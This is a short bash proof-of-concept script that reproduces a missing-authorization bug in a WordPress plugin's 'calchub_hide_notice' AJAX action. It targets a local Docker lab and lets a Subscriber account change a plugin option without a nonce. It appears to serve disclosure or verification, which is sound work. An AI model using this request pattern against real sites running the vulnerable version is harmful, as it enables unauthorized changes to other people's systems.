#!/usr/bin/env bash
# Missing Authorization on wp_ajax_calchub_hide_notice:
# any authenticated user (here: a Subscriber) can change the plugin option
# without any nonce or capability check.
#
# Requires the lab Docker containers (lab/docker-compose.yml) and a plugin
# version that still has the bug (1.6.3 does).
set -u
WPCLI=docker-test-wpcli-1
SITE=http://localhost:8090
LOW_USER=low1
LOW_PASS='LowPass123!'

# ensure a low-privileged user exists
docker exec "$WPCLI" wp user get "$LOW_USER" --path=/var/www/html --allow-root >/dev/null 2>&1 \
  || docker exec "$WPCLI" wp user create "$LOW_USER" "$LOW_USER@example.com" --role=subscriber \
       --user_pass="$LOW_PASS" --path=/var/www/html --allow-root

echo "== BEFORE =="
docker exec "$WPCLI" wp option get calchub_notice_status --path=/var/www/html --allow-root 2>&1 | tail -1

echo "== log in as Subscriber '$LOW_USER' =="
CJ=$(mktemp)
curl -s -c "$CJ" "$SITE/wp-login.php" >/dev/null
curl -s -b "$CJ" -c "$CJ" \
  --data-urlencode "log=$LOW_USER" --data-urlencode "pwd=$LOW_PASS" \
  --data "wp-submit=Log+In&testcookie=1&redirect_to=$SITE/wp-admin/" \
  "$SITE/wp-login.php" -o /dev/null -w "login http=%{http_code}\n"

echo "== call AJAX action with NO nonce, as Subscriber =="
curl -s -b "$CJ" -X POST "$SITE/wp-admin/admin-ajax.php" \
  --data "action=calchub_hide_notice" -w "\nHTTP=%{http_code}\n"

echo "== AFTER =="
docker exec "$WPCLI" wp option get calchub_notice_status --path=/var/www/html --allow-root 2>&1 | tail -1
echo "   ^ if this prints 'read', a Subscriber changed the option (missing authorization)."
rm -f "$CJ"
